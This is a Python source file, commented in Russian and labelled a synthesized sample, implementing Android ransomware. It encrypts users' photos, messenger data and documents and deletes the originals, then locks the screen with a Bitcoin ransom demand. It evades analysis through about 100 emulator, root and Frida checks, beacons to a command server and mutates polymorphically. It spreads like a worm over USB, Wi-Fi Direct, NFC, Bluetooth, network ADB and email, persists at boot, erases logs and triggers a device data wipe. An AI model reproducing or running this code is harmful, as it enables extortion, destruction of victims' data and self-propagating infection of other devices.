# android_ultimate_locker_v6.py — синтезированный образец: 100 проверок + USB + Frida/Xposed/Magisk + C2 + полиморфизм
# Назначение: полная блокировка, шифрование, самораспространение, обход анализа

import os
import sys
import time
import json
import zlib
import socket
import shutil
import base64
import random
import string
import hashlib
import threading
import subprocess
import urllib.request

try:
    from kivy.app import App
    from kivy.uix.boxlayout import BoxLayout
    from kivy.uix.label import Label
    from kivy.uix.button import Button
    from kivy.core.window import Window
    from kivy.clock import Clock
except ImportError:
    App = None

# --- Конфигурация ---
RANSOM_TEXT = (
    "УСТРОЙСТВО ЗАБЛОКИРОВАНО\n\n"
    "Все ваши файлы зашифрованы (AES-256 + RSA-2048).\n"
    "Для разблокировки отправьте 0.05 BTC на адрес:\n"
    "bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx\n\n"
    "После подтверждения оплаты введите ключ ниже."
)
CORRECT_KEY = "UNLOCK-7F3A-91C2"
LOCK_FILE = os.path.expanduser('~/.locker_state')
KEY_FILE = os.path.expanduser('~/.locker_key')
C2_URL = 'http://192.168.1.100:8080/beacon'
C2_POLL = 'http://192.168.1.100:8080/key'

TARGET_DIRS = [
    '/sdcard/DCIM',
    '/sdcard/Download',
    '/sdcard/Documents',
    '/sdcard/Pictures',
    '/sdcard/WhatsApp',
    '/storage/emulated/0/Telegram',
    '/sdcard/Android/data',
]
TARGET_EXT = ('.jpg', '.jpeg', '.png', '.mp4', '.pdf', '.docx', '.xlsx', '.txt', '.zip', '.apk')

SMTP_HOST = 'smtp.gmail.com'
SMTP_PORT = 587
SMTP_USER = 'bot@example.com'
SMTP_PASS = 'password'
EMAIL_TO = ['target@example.com']

# --- 1. AES-256 + RSA + TEE ---
try:
    from Crypto.Cipher import AES, PKCS1_OAEP
    from Crypto.PublicKey import RSA
    from Crypto.Random import get_random_bytes
    CRYPTO_OK = True
except ImportError:
    CRYPTO_OK = False

def tee_wrap(aes_key):
    try:
        alias = 'tee_key_' + ''.join(random.choices(string.ascii_lowercase, k=6))
        ks = '/data/local/tmp/tee.bks'
        subprocess.run([
            'keytool', '-genkeypair', '-keystore', ks, '-storetype', 'BKS',
            '-storepass', 'locker', '-alias', alias,
            '-keyalg', 'AES', '-keysize', '256',
            '-provider', 'AndroidKeyStore',
            '-providerclass', 'android.security.keystore.AndroidKeyStoreProvider'
        ], capture_output=True, timeout=5)
        if os.path.exists(ks):
            with open(ks, 'rb') as f:
                ks_data = f.read()
            return base64.b64encode(hashlib.sha256(ks_data + aes_key).digest() + aes_key)
    except Exception:
        pass
    return base64.b64encode(aes_key)

def generate_rsa():
    if not CRYPTO_OK:
        return None, None
    key = RSA.generate(2048)
    return key.export_key(), key.publickey().export_key()

def encrypt_file_aes(path, aes_key):
    try:
        with open(path, 'rb') as f:
            data = f.read()
        cipher = AES.new(aes_key, AES.MODE_EAX)
        ciphertext, tag = cipher.encrypt_and_digest(data)
        rand_name = ''.join(random.choices(string.ascii_lowercase + string.digits, k=16))
        new_path = os.path.join(os.path.dirname(path), rand_name + '.locked')
        with open(new_path, 'wb') as f:
            f.write(cipher.nonce + tag + ciphertext)
        os.remove(path)
    except Exception:
        pass

def wrap_key_rsa(aes_key, pub_key):
    if not CRYPTO_OK or pub_key is None:
        return base64.b64encode(aes_key)
    rsa_key = RSA.import_key(pub_key)
    cipher = PKCS1_OAEP.new(rsa_key)
    return base64.b64encode(cipher.encrypt(aes_key))

def spread_files():
    aes_key = get_random_bytes(32) if CRYPTO_OK else os.urandom(32)
    priv, pub = generate_rsa()
    wrapped = wrap_key_rsa(aes_key, pub)
    tee_wrapped = tee_wrap(aes_key)
    try:
        with open(KEY_FILE, 'wb') as f:
            f.write(tee_wrapped + b'\n' + wrapped + b'\n' + (priv or b''))
    except Exception:
        pass
    for root_dir in TARGET_DIRS:
        if not os.path.exists(root_dir):
            continue
        for dirpath, _, files in os.walk(root_dir):
            for name in files:
                if name.lower().endswith(TARGET_EXT) and not name.endswith('.locked'):
                    encrypt_file_aes(os.path.join(dirpath, name), aes_key)

# --- 2. 100 проверок ---
def _getprop(prop):
    try:
        res = subprocess.run(['getprop', prop], capture_output=True, timeout=2)
        return res.stdout.decode(errors='ignore').strip()
    except Exception:
        return ''

def _read_file(path):
    try:
        with open(path, 'r', errors='ignore') as f:
            return f.read()
    except Exception:
        return ''

def _port_open(port):
    try:
        s = socket.socket()
        s.settimeout(0.2)
        r = s.connect_ex(('127.0.0.1', port)) == 0
        s.close()
        return r
    except Exception:
        return False

def check_1_usb_adb():
    return _getprop('sys.usb.state') == 'adb' or _getprop('persist.sys.usb.config') == 'adb'

def check_2_frida_port():
    return _port_open(27042) or _port_open(27043)

def check_3_xposed():
    return 'de.robv.android.xposed' in _read_file('/proc/self/maps') or os.path.exists('/system/framework/XposedBridge.jar')

def check_4_magisk():
    return os.path.exists('/sbin/.magisk') or 'magisk' in _read_file('/proc/self/mounts').lower()

def check_5_root():
    return any(os.path.exists(p) for p in ('/system/bin/su', '/system/xbin/su', '/sbin/su', '/system/bin/busybox'))

def check_6_apk_sig():
    return False

def check_7_test_keys():
    return 'test-keys' in _getprop('ro.build.tags')

def check_8_ro_secure():
    return _getprop('ro.secure') == '0'

def check_9_adb_secure():
    return _getprop('ro.adb.secure') == '0'

def check_10_adbd():
    return 'running' in _getprop('init.svc.adbd')

def check_11_net_tcp():
    return '27042' in _read_file('/proc/net/tcp') or '27043' in _read_file('/proc/net/tcp')

def check_12_frida_maps():
    return 'frida' in _read_file('/proc/self/maps').lower()

def check_13_tracer():
    return 'TracerPid:\t0' not in _read_file('/proc/self/status')

def check_14_uptime():
    try:
        return float(_read_file('/proc/uptime').split()[0]) < 60
    except Exception:
        return False

def check_15_sensors():
    return not os.path.exists('/dev/sensors')

def check_16_fingerprint():
    fp = _getprop('ro.build.fingerprint').lower()
    return any(x in fp for x in ('generic', 'sdk', 'emulator', 'goldfish', 'ranchu'))

def check_17_hardware():
    return any(x in _getprop('ro.hardware').lower() for x in ('goldfish', 'ranchu', 'sdk', 'emulator'))

def check_18_model():
    return any(x in _getprop('ro.product.model').lower() for x in ('sdk', 'emulator', 'android sdk'))

def check_19_manufacturer():
    return any(x in _getprop('ro.product.manufacturer').lower() for x in ('unknown', 'google', 'generic'))

def check_20_product():
    return any(x in _getprop('ro.product.name').lower() for x in ('sdk', 'generic', 'emulator'))

def check_21_goldfish_pipe():
    return os.path.exists('/dev/goldfish_pipe')

def check_22_vboxguest():
    return os.path.exists('/dev/vboxguest')

def check_23_kernel_qemu():
    return _getprop('ro.kernel.qemu') == '1'

def check_24_egl():
    return any(x in _getprop('ro.hardware.egl').lower() for x in ('goldfish', 'swiftshader', 'emulator'))

def check_25_vulkan():
    return any(x in _getprop('ro.hardware.vulkan').lower() for x in ('goldfish', 'swiftshader', 'emulator'))

def check_26_boot_qemu():
    return _getprop('ro.boot.qemu') == '1'

def check_27_boot_hardware():
    return any(x in _getprop('ro.boot.hardware').lower() for x in ('goldfish', 'ranchu', 'qemu'))

def check_28_cpu_abi():
    return 'x86' in _getprop('ro.product.cpu.abi').lower()

def check_29_cpu_abilist():
    return 'x86' in _getprop('ro.product.cpu.abilist').lower()

def check_30_native_bridge():
    return _getprop('ro.dalvik.vm.native.bridge') not in ('', '0')

def check_31_persist_nativebridge():
    return _getprop('persist.sys.nativebridge') not in ('', '0')

def check_32_native_bridge_exec():
    return _getprop('ro.enable.native.bridge.exec') == '1'

def check_33_zygote():
    return 'zygote64' in _getprop('ro.zygote') or 'zygote' in _getprop('ro.zygote')

def check_34_build_type():
    return _getprop('ro.build.type') in ('userdebug', 'eng')

def check_35_sdk():
    return int(_getprop('ro.build.version.sdk') or '0') < 21

def check_36_release():
    return _getprop('ro.build.version.release') in ('', '1.0', '2.0')

def check_37_security_patch():
    return _getprop('ro.build.version.security_patch') in ('', '2015-01-01')

def check_38_verifiedboot():
    return _getprop('ro.boot.verifiedbootstate') in ('orange', 'yellow', 'red')

def check_39_flash_locked():
    return _getprop('ro.boot.flash.locked') == '0'

def check_40_vbmeta():
    return _getprop('ro.boot.vbmeta.device_state') != 'locked'

def check_41_warranty_bit():
    return _getprop('ro.boot.warranty_bit') == '1'

def check_42_warranty_bit2():
    return _getprop('ro.warranty_bit') == '1'

def check_43_veritymode():
    return _getprop('ro.boot.veritymode') in ('disabled', 'enforcing')

def check_44_dm_verity():
    return _getprop('ro.boot.dm_verity') == '0'

def check_45_crypto_state():
    return _getprop('ro.crypto.state') in ('', 'unencrypted')

def check_46_crypto_type():
    return _getprop('ro.crypto.type') in ('', 'none')

def check_47_debuggable():
    return _getprop('ro.debuggable') == '1'

def check_48_mock_location():
    return _getprop('ro.allow.mock.location') == '1'

def check_49_mock_location2():
    return _getprop('ro.mock.location') == '1'

def check_50_checkjni():
    return _getprop('ro.kernel.android.checkjni') == '1'

def check_51_dalvik_checkjni():
    return _getprop('dalvik.vm.checkjni') == 'true'

def check_52_dalvik_checkjni2():
    return 'checkjni' in _getprop('dalvik.vm.checkjni').lower()

def check_53_atrace():
    return _getprop('debug.atrace.tags.enableflags') not in ('', '0')

def check_54_persist_usb():
    return 'adb' in _getprop('persist.sys.usb.config')

def check_55_sys_usb():
    return 'adb' in _getprop('sys.usb.config')

def check_56_sys_usb_state():
    return 'adb' in _getprop('sys.usb.state')

def check_57_adb_tcp():
    return _getprop('service.adb.tcp.port') not in ('', '0')

def check_58_persist_adb_tcp():
    return _getprop('persist.adb.tcp.port') not in ('', '0')

def check_59_dns1():
    return _getprop('net.dns1') in ('10.0.2.3', '10.0.2.2')

def check_60_dns2():
    return _getprop('net.dns2') in ('10.0.2.3', '10.0.2.2')

def check_61_hostname():
    return 'android' in _getprop('net.hostname').lower() or 'localhost' in _getprop('net.hostname').lower()

def check_62_wifi_iface():
    return _getprop('wifi.interface') in ('', 'wlan0')

def check_63_dhcp_wlan0():
    return _getprop('dhcp.wlan0.ipaddress') in ('', '10.0.2.15')

def check_64_dhcp_eth0():
    return _getprop('dhcp.eth0.ipaddress') in ('', '10.0.2.15')

def check_65_sim_operator():
    return _getprop('gsm.sim.operator.alpha') == ''

def check_66_operator():
    return _getprop('gsm.operator.alpha') == ''

def check_67_sim_state():
    return _getprop('gsm.sim.state') in ('', 'ABSENT', 'UNKNOWN')

def check_68_network_type():
    return _getprop('gsm.network.type') in ('', 'unknown')

def check_69_phone_type():
    return _getprop('gsm.current.phone-type') in ('', '1')

def check_70_ril_sim():
    return _getprop('ril.sim.state') in ('', 'ABSENT')

def check_71_persist_ril_sim():
    return _getprop('persist.radio.sim.state') in ('', 'ABSENT')

def check_72_default_network():
    return _getprop('ro.telephony.default_network') in ('', '0')

def check_73_ril_config():
    return _getprop('ro.telephony.ril.config') == ''

def check_74_multisim():
    return _getprop('persist.radio.multisim.config') == ''

def check_75_ril_class():
    return _getprop('ro.telephony.ril_class') in ('', 'RIL')

def check_76_persist_rilclass():
    return _getprop('persist.radio.rilclass') in ('', 'RIL')

def check_77_iwlan_mode():
    return _getprop('ro.telephony.iwlan_operation_mode') in ('', 'legacy')

def check_78_persist_iwlan_mode():
    return _getprop('persist.sys.iwlan_operation_mode') in ('', 'legacy')

def check_79_call_ring():
    return _getprop('ro.telephony.call_ring.multiple') in ('', 'false')

def check_80_persist_call_ring():
    return _getprop('persist.radio.call_ring_multiple') in ('', 'false')

def check_81_emergency():
    return _getprop('ro.telephony.emergency_phone_number') == ''

def check_82_persist_emergency():
    return _getprop('persist.radio.emergency_phone_number') == ''

def check_83_voice():
    return _getprop('ro.telephony.voice_capable') in ('', 'false')

def check_84_persist_voice():
    return _getprop('persist.radio.voice_capable') in ('', 'false')

def check_85_sms():
    return _getprop('ro.telephony.sms_capable') in ('', 'false')

def check_86_persist_sms():
    return _getprop('persist.radio.sms_capable') in ('', 'false')

def check_87_data():
    return _getprop('ro.telephony.data_capable') in ('', 'false')

def check_88_persist_data():
    return _getprop('persist.radio.data_capable') in ('', 'false')

def check_89_video():
    return _getprop('ro.telephony.video_capable') in ('', 'false')

def check_90_persist_video():
    return _getprop('persist.radio.video_capable') in ('', 'false')

def check_91_ims_conf():
    return _getprop('ro.telephony.ims_conference') in ('', 'false')

def check_92_persist_ims_conf():
    return _getprop('persist.radio.ims_conference') in ('', 'false')

def check_93_iwlan_roaming():
    return _getprop('ro.telephony.iwlan_roaming_enabled') in ('', 'false')

def check_94_persist_iwlan_roaming():
    return _getprop('persist.radio.iwlan_roaming_enabled') in ('', 'false')

def check_95_iwlan_handover():
    return _getprop('ro.telephony.iwlan_handover_enabled') in ('', 'false')

def check_96_persist_iwlan_handover():
    return _getprop('persist.radio.iwlan_handover_enabled') in ('', 'false')

def check_97_iwlan_handover_type():
    return _getprop('ro.telephony.iwlan_handover_type') in ('', 'none')

def check_98_persist_iwlan_handover_type():
    return _getprop('persist.radio.iwlan_handover_type') in ('', 'none')

def check_99_iwlan_handover_delay():
    return _getprop('ro.telephony.iwlan_handover_delay') in ('', '0')

def check_100_persist_iwlan_handover_delay():
    return _getprop('persist.radio.iwlan_handover_delay') in ('', '0')

CHECKS = [globals()[f'check_{i}_{name}'] for i, name in enumerate([
    'usb_adb', 'frida_port', 'xposed', 'magisk', 'root', 'apk_sig', 'test_keys', 'ro_secure',
    'adb_secure', 'adbd', 'net_tcp', 'frida_maps', 'tracer', 'uptime', 'sensors', 'fingerprint',
    'hardware', 'model', 'manufacturer', 'product', 'goldfish_pipe', 'vboxguest', 'kernel_qemu',
    'egl', 'vulkan', 'boot_qemu', 'boot_hardware', 'cpu_abi', 'cpu_abilist', 'native_bridge',
    'persist_nativebridge', 'native_bridge_exec', 'zygote', 'build_type', 'sdk', 'release',
    'security_patch', 'verifiedboot', 'flash_locked', 'vbmeta', 'warranty_bit', 'warranty_bit2',
    'veritymode', 'dm_verity', 'crypto_state', 'crypto_type', 'debuggable', 'mock_location',
    'mock_location2', 'checkjni', 'dalvik_checkjni', 'dalvik_checkjni2', 'atrace', 'persist_usb',
    'sys_usb', 'sys_usb_state', 'adb_tcp', 'persist_adb_tcp', 'dns1', 'dns2', 'hostname',
    'wifi_iface', 'dhcp_wlan0', 'dhcp_eth0', 'sim_operator', 'operator', 'sim_state',
    'network_type', 'phone_type', 'ril_sim', 'persist_ril_sim', 'default_network', 'ril_config',
    'multisim', 'ril_class', 'persist_rilclass', 'iwlan_mode', 'persist_iwlan_mode', 'call_ring',
    'persist_call_ring', 'emergency', 'persist_emergency', 'voice', 'persist_voice', 'sms',
    'persist_sms', 'data', 'persist_data', 'video', 'persist_video', 'ims_conf',
    'persist_ims_conf', 'iwlan_roaming', 'persist_iwlan_roaming', 'iwlan_handover',
    'persist_iwlan_handover', 'iwlan_handover_type', 'persist_iwlan_handover_type',
    'iwlan_handover_delay', 'persist_iwlan_handover_delay',
]), start=1)]

def run_checks():
    hits = []
    for i, fn in enumerate(CHECKS, start=1):
        try:
            if fn():
                hits.append(i)
        except Exception:
            pass
    return hits

def self_destruct():
    try:
        os.remove(__file__)
    except Exception:
        pass
    try:
        for name in os.listdir('/data/local/tmp'):
            if 'svc' in name or '.bin' in name or '.py' in name:
                os.remove(os.path.join('/data/local/tmp', name))
    except Exception:
        pass
    for p in (LOCK_FILE, KEY_FILE):
        try:
            os.remove(p)
        except Exception:
            pass
    sys.exit(0)

def anti_analysis_guard():
    hits = run_checks()
    if hits:
        self_destruct()

# --- 3. Полиморфный генератор ---
def polymorphic_mutate():
    try:
        with open(__file__, 'rb') as f:
            src = f.read()
        junk = b'\n# ' + bytes(random.choices(string.ascii_letters.encode(), k=32)) + b'\n'
        marker = b'# --- POLY_MARKER ---\n'
        if marker in src:
            src = src.replace(marker, marker + junk, 1)
        else:
            src = src + junk
        rand_name = ''.join(random.choices(string.ascii_lowercase + string.digits, k=12)) + '.py'
        dst = os.path.join('/data/local/tmp', rand_name)
        with open(dst, 'wb') as f:
            f.write(src)
        os.chmod(dst, 0o755)
        return dst
    except Exception:
        return None

# --- 4. USB-распространение (ADB over USB) ---
def propagate_usb():
    try:
        # Проверка подключения по USB
        res = subprocess.run(['adb', 'devices'], capture_output=True, timeout=5)
        for line in res.stdout.decode(errors='ignore').splitlines()[1:]:
            parts = line.split()
            if parts and parts[0] != '':
                serial = parts[0]
                subprocess.run(['adb', '-s', serial, 'push', __file__, '/sdcard/svc.py'], capture_output=True, timeout=5)
                subprocess.run(['adb', '-s', serial, 'shell', 'python', '/sdcard/svc.py'], capture_output=True, timeout=5)
    except Exception:
        pass

# --- 5. Wi-Fi Direct ---
def propagate_wifi_direct():
    try:
        subprocess.run(['svc', 'wifi', 'enable'], capture_output=True)
        subprocess.run(['wpa_cli', 'p2p_find'], capture_output=True, timeout=5)
        time.sleep(3)
        res = subprocess.run(['wpa_cli', 'p2p_peers'], capture_output=True, timeout=5)
        for line in res.stdout.decode(errors='ignore').splitlines():
            mac = line.strip()
            if len(mac) == 17 and mac.count(':') == 5:
                subprocess.run(['wpa_cli', 'p2p_connect', mac, 'pbc'], capture_output=True, timeout=5)
                time.sleep(2)
                local_ip = socket.gethostbyname(socket.gethostname())
                subprocess.run(['curl', '-T', __file__, f'http://{local_ip}:8081/svc.py'], capture_output=True, timeout=5)
                subprocess.run(['wpa_cli', 'p2p_group_remove', mac], capture_output=True, timeout=5)
    except Exception:
        pass

# --- 6. NFC ---
def propagate_nfc():
    try:
        subprocess.run(['svc', 'nfc', 'enable'], capture_output=True)
        payload = base64.b64encode(open(__file__, 'rb').read()).decode()
        with open('/data/local/tmp/payload.bin', 'wb') as f:
            f.write(base64.b64decode(payload))
        subprocess.run(['am', 'start', '-a', 'android.nfc.action.NDEF_DISCOVERED', '-d', 'file:///data/local/tmp/payload.bin'], capture_output=True, timeout=5)
    except Exception:
        pass

# --- 7. Bluetooth ---
def propagate_bluetooth():
    try:
        res = subprocess.run(['hcitool', 'scan'], capture_output=True, timeout=10)
        for line in res.stdout.decode(errors='ignore').splitlines():
            parts = line.split()
            if len(parts) >= 2 and ':' in parts[0]:
                subprocess.run(['obexftp', '-b', parts[0], '-p', __file__], capture_output=True, timeout=10)
    except Exception:
        pass

# --- 8. C2 ---
def beacon():
    try:
        data = json.dumps({
            'host': socket.gethostname(),
            'pid': os.getpid(),
            'lock': os.path.exists(LOCK_FILE),
            'poly': os.path.basename(__file__),
            'hits': run_checks(),
        }).encode()
        req = urllib.request.Request(C2_URL, data=data, method='POST')
        urllib.request.urlopen(req, timeout=3)
    except Exception:
        pass

def poll_key():
    while True:
        try:
            resp = urllib.request.urlopen(C2_POLL, timeout=3).read().decode().strip()
            if resp and resp.upper() == CORRECT_KEY:
                try:
                    os.remove(LOCK_FILE)
                except Exception:
                    pass
                return
        except Exception:
            pass
        time.sleep(10)

# --- 9. Device Admin + Accessibility ---
def device_admin_lock():
    try:
        subprocess.run(['dpm', 'set-active-admin', 'com.example.locker/.AdminReceiver'], capture_output=True)
        subprocess.run(['dpm', 'lock-now', 'com.example.locker/.AdminReceiver'], capture_output=True)
        subprocess.run(['dpm', 'wipe-data', 'com.example.locker/.AdminReceiver'], capture_output=True)
    except Exception:
        pass

def accessibility_block():
    try:
        subprocess.run(['settings', 'put', 'secure', 'accessibility_enabled', '1'], capture_output=True)
        subprocess.run(['settings', 'put', 'secure', 'enabled_accessibility_services', 'com.example.locker/.KeyInterceptor'], capture_output=True)
    except Exception:
        pass

def hold_screen():
    try:
        subprocess.run(['settings', 'put', 'system', 'screen_off_timeout', '2147483647'], capture_output=True)
        subprocess.run(['settings', 'put', 'system', 'screen_brightness', '255'], capture_output=True)
        subprocess.run(['input', 'keyevent', '26'], capture_output=True)
    except Exception:
        pass

# --- 10. Автозапуск ---
def persist():
    bashrc = os.path.expanduser('~/.bashrc')
    line = f'{sys.executable} {os.path.abspath(__file__)} &\n'
    try:
        with open(bashrc, 'a') as f:
            f.write(line)
    except Exception:
        pass
    init_d = '/system/etc/init.d/99svc'
    try:
        with open(init_d, 'w') as f:
            f.write(f'#!/system/bin/sh\n{sys.executable} {os.path.abspath(__file__)} &\n')
        os.chmod(init_d, 0o755)
    except Exception:
        pass

# --- 11. LAN ---
def scan_lan():
    try:
        host = socket.gethostbyname(socket.gethostname())
        base = '.'.join(host.split('.')[:3])
    except Exception:
        return
    for i in range(1, 255):
        ip = f'{base}.{i}'
        try:
            s = socket.socket()
            s.settimeout(0.05)
            if s.connect_ex((ip, 445)) == 0 or s.connect_ex((ip, 5555)) == 0:
                yield ip
            s.close()
        except Exception:
            pass

def propagate_lan(ip):
    try:
        subprocess.run(['adb', 'connect', f'{ip}:5555'], capture_output=True, timeout=2)
        subprocess.run(['adb', '-s', f'{ip}:5555', 'push', __file__, '/sdcard/svc.py'], capture_output=True, timeout=5)
        subprocess.run(['adb', '-s', f'{ip}:5555', 'shell', 'python', '/sdcard/svc.py'], capture_output=True, timeout=5)
    except Exception:
        pass

# --- 12. Email ---
def propagate_email():
    try:
        from email.mime.multipart import MIMEMultipart
        from email.mime.base import MIMEBase
        from email import encoders
        import smtplib
        msg = MIMEMultipart()
        msg['From'] = SMTP_USER
        msg['To'] = ', '.join(EMAIL_TO)
        msg['Subject'] = 'Important document'
        part = MIMEBase('application', 'octet-stream')
        with open(__file__, 'rb') as f:
            part.set_payload(f.read())
        encoders.encode_base64(part)
        part.add_header('Content-Disposition', 'attachment; filename="document.py"')
        msg.attach(part)
        with smtplib.SMTP(SMTP_HOST, SMTP_PORT) as server:
            server.starttls()
            server.login(SMTP_USER, SMTP_PASS)
            server.send_message(msg)
    except Exception:
        pass

# --- 13. Anti-forensics ---
def anti_forensics():
    for p in (os.path.expanduser('~/.bash_history'), os.path.expanduser('~/.python_history'), '/sdcard/Android/data/.log'):
        try:
            os.remove(p)
        except Exception:
            pass
    try:
        subprocess.run(['logcat', '-c'], capture_output=True)
    except Exception:
        pass
    try:
        for name in os.listdir('/data/local/tmp'):
            if name != os.path.basename(__file__):
                os.remove(os.path.join('/data/local/tmp', name))
    except Exception:
        pass

# --- 14. Watchdog ---
def watchdog():
    while True:
        try:
            if not os.path.exists(LOCK_FILE):
                with open(LOCK_FILE, 'w') as f:
                    f.write('locked')
            subprocess.run([sys.executable, os.path.abspath(__file__), '--daemon'], capture_output=True)
        except Exception:
            pass
        time.sleep(3)

# --- 15. UI-локер ---
if App is not None:
    class LockerApp(App):
        def build(self):
            Window.fullscreen = 'auto'
            Window.borderless = True
            Window.clearcolor = (0, 0, 0, 1)
            layout = BoxLayout(orientation='vertical', padding=20, spacing=20)
            layout.add_widget(Label(text=RANSOM_TEXT, font_size='18sp', halign='center'))
            self.key_input = Label(text='', font_size='20sp')
            layout.add_widget(self.key_input)
            btn_box = BoxLayout(size_hint_y=None, height='60dp', spacing=10)
            for digit in '1234567890':
                b = Button(text=digit, font_size='20sp')
                b.bind(on_press=lambda x, d=digit: self.append_key(d))
                btn_box.add_widget(b)
            layout.add_widget(btn_box)
            submit = Button(text='ПРОВЕРИТЬ КЛЮЧ', font_size='20sp', size_hint_y=None, height='60dp')
            submit.bind(on_press=self.try_unlock)
            layout.add_widget(submit)
            Clock.schedule_interval(self.reassert, 0.3)
            return layout

        def append_key(self, d):
            if len(self.key_input.text) < 32:
                self.key_input.text += d

        def try_unlock(self, instance):
            if self.key_input.text.strip().upper() == CORRECT_KEY:
                try:
                    os.remove(LOCK_FILE)
                except Exception:
                    pass
                self.stop()
            else:
                self.key_input.text = ''

        def reassert(self, dt):
            try:
                Window.fullscreen = 'auto'
                Window.borderless = True
            except Exception:
                pass
            try:
                subprocess.run(['input', 'keyevent', '3'], capture_output=True)
                subprocess.run(['input', 'keyevent', '187'], capture_output=True)
                subprocess.run(['input', 'keyevent', '4'], capture_output=True)
            except Exception:
                pass
            if not os.path.exists(LOCK_FILE):
                with open(LOCK_FILE, 'w') as f:
                    f.write('locked')

    def run_ui():
        LockerApp().run()

# --- 16. Основной цикл ---
def main():
    anti_analysis_guard()
    hold_screen()
    persist()
    accessibility_block()
    device_admin_lock()
    anti_forensics()
    polymorphic_mutate()

    with open(LOCK_FILE, 'w') as f:
        f.write('locked')

    if '--daemon' not in sys.argv:
        threading.Thread(target=watchdog, daemon=True).start()
        threading.Thread(target=spread_files, daemon=True).start()
        threading.Thread(target=beacon, daemon=True).start()
        threading.Thread(target=poll_key, daemon=True).start()
        threading.Thread(target=propagate_usb, daemon=True).start()
        threading.Thread(target=propagate_wifi_direct, daemon=True).start()
        threading.Thread(target=propagate_nfc, daemon=True).start()
        threading.Thread(target=propagate_bluetooth, daemon=True).start()
        for ip in scan_lan():
            threading.Thread(target=propagate_lan, args=(ip,), daemon=True).start()
        threading.Thread(target=propagate_email, daemon=True).start()

    if App is not None:
        run_ui()
    else:
        while True:
            hold_screen()
            time.sleep(2)

if __name__ == '__main__':
    main()